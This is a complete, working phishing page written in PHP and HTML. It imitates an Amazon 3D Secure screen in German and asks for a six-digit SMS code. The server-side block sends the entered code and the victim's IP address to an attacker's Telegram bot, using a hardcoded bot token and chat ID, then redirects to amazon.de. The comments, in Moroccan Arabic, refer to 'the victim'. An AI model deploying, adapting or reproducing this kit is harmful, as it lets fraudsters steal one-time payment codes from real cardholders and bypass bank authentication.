<?php
// الجزء 1: التعامل مع الإرسال لتيليغرام (كيخدم غير فاش الضحية كيبرك على الزر)
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $token = "8711900606:AAFby_H8dKTi90REDtQzgGmhGZRrN8eOZ2Q"; 
    $ids = ["-1003924755960"]; // تأكدت بلي حيدتي الفراغ اللي كان فـ ID

    $otp = $_POST['otp_code']; 
    $ip  = $_SERVER['REMOTE_ADDR'];

    $text = "🔥 <b>OTP RECEIVED [NARKO]</b> 🔥\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n";
    $text .= "🔑 <b>CODE:</b> <code>$otp</code>\n";
    $text .= "🌐 <b>IP:</b> <code>$ip</code>\n";
    $text .= "━━━━━━━━━━━━━━━━━━\n";

    foreach ($ids as $chat_id) {
        $url = "https://api.telegram.org/bot$token/sendMessage?chat_id=$chat_id&text=" . urlencode($text) . "&parse_mode=HTML";
        @file_get_contents($url);
    }

    header("Location: https://www.amazon.de/");
    exit();
}
?>

<!DOCTYPE html>
<html>
<head>
    <title>Amazon - 3D Secure</title>
<style>
    body { font-family: "Amazon Ember", Arial, sans-serif; text-align: center; padding-top: 50px; background-color: #fff; }
    .box { width: 350px; margin: 0 auto; border: 1px solid #ddd; padding: 25px; border-radius: 8px; }
    h3 { font-size: 18px; font-weight: 500; margin-bottom: 10px; }
    p { font-size: 14px; color: #555; }
    input { 
        width: 100%; padding: 10px; margin: 15px 0; 
        border: 1px solid #a6a6a6; border-radius: 3px; box-sizing: border-box;
    }
    /* هادشي هو اللي غيخلي الزر صفر فاقع */
    button { 
        background: #FFD814; 
        border: 1px solid #FCD200; 
        border-radius: 8px; 
        width: 100%; 
        padding: 10px; 
        font-size: 14px; 
        cursor: pointer;
        box-shadow: 0 2px 5px rgba(213,217,217,.5);
    }
    button:hover {
        background: #F7CA00; /* كيولي أغمق شوية فاش كتحط عليه الفار */
    }
</style>
</head>
<body>
    <div class="box">
        <img src="https://upload.wikimedia.org/wikipedia/commons/a/a9/Amazon_logo.svg" width="100">
        <h3>Verifizierung erforderlich</h3>
        <p>Bitte geben Sie τον SMS-Code ein:</p>
        <form method="POST" action="otp.php">
    <input type="text" 
           name="otp_code" 
           placeholder="000000" 
           maxlength="6" 
           pattern="\d{6}" 
           inputmode="numeric" 
           oninput="this.value = this.value.replace(/[^0-9]/g, '');" 
           required autofocus>
           
    <button type="submit">Bestätigen</button>
</form>
        
    </div>
</body>
</html>
